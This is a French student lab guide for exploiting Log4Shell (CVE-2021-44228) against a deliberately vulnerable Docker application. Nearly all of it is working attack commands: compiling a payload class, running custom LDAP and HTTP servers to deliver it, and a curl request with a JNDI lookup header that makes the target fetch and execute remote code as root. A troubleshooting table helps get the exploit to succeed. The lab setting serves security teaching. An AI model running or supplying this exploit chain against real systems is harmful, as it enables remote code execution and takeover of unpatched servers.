# TP Exploitation de Log4Shell (CVE-2021-44228)

**Projet Réseaux & Sécurité**

## Arborescence du dépôt

```
.
├── payload/
│   └── Exploit.java     ← la charge utile (compilée en Exploit.class)
├── ldap_server.py       ← serveur LDAP maison (renvoie la référence JNDI)
└── http_server.py       ← serveur HTTP maison (livre Exploit.class)
```

> `HOST_IP` = l'IP de votre Kali vue depuis le conteneur Docker. **C'est `172.17.0.1`** par défaut.
> Vérifiez avec : `ip addr show docker0 | grep -oP 'inet \K[\d.]+'`

---

## 1. Prérequis

```bash
sudo apt update
sudo apt install -y docker.io python3 git default-jdk
sudo systemctl start docker
```

---

## 2. Mise en place pas à pas

> **4 terminaux** ouverts simultanément. Lancez les serveurs (T2 et T3) **avant** la requête (T4).

### Terminal 1 : Lancer la cible vulnérable

```bash
git clone https://github.com/christophetd/log4shell-vulnerable-app.git
cd log4shell-vulnerable-app
sudo docker build -t vulnerable-app .
sudo docker run --name vuln --rm -p 8080:8080 vulnerable-app
```


### Compiler le payload

```bash
git clone https://github.com/AMulceyDev/reseau-securite.git log4shell-exploit
cd log4shell-exploit
javac --release 8 payload/Exploit.java     # Java 8 obligatoire (cible en Java 8)
ls payload/Exploit.class                   # doit exister
```

### Terminal 2 : Serveur HTTP (sert Exploit.class)

```bash
python3 http_server.py payload/Exploit.class
```

### Terminal 3 : Serveur LDAP

```bash
python3 ldap_server.py http://172.17.0.1:8000/
```

### Terminal 4 : Déclencher l'attaque

```bash
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://172.17.0.1:1389/cn=Exploit}'
```

### Vérifier la RCE ✅

Après le déclenchement :
- **Terminal 3 (LDAP)** affiche `reference envoyee -> ...`
- **Terminal 2 (HTTP)** affiche `GET /Exploit.class`
- La preuve, écrite par notre code **sur la cible** :
```bash
sudo docker exec vuln cat /tmp/pwned # dans le terminal 4
```
→ `uid=0(root) ...`

---

## 3. Dépannage

| Symptôme | Cause | Correctif |
|---|---|---|
| LDAP reçoit la requête mais pas de RCE | cible en Java ≥ 8u191 | utiliser l'image Docker fournie (Java 8u181) |
| `UnsupportedClassVersionError` côté HTTP | `Exploit.class` compilé trop récent | recompiler avec `javac --release 8` |
| Rien n'arrive au LDAP | mauvais `HOST_IP` | vérifier `ip addr show docker0` et corriger l'en-tête |
| `curl` ne déclenche rien | en-tête mal échappé | garder les **quotes simples** autour du `${...}` |
| `docker: name "vuln" is already in use` | conteneur déjà lancé | `sudo docker rm -f vuln` puis relancer |

---

### Réf
- CVE-2021-44228 (NVD) Apache Log4j Security Advisory
- Application cible : https://github.com/christophetd/log4shell-vulnerable-app
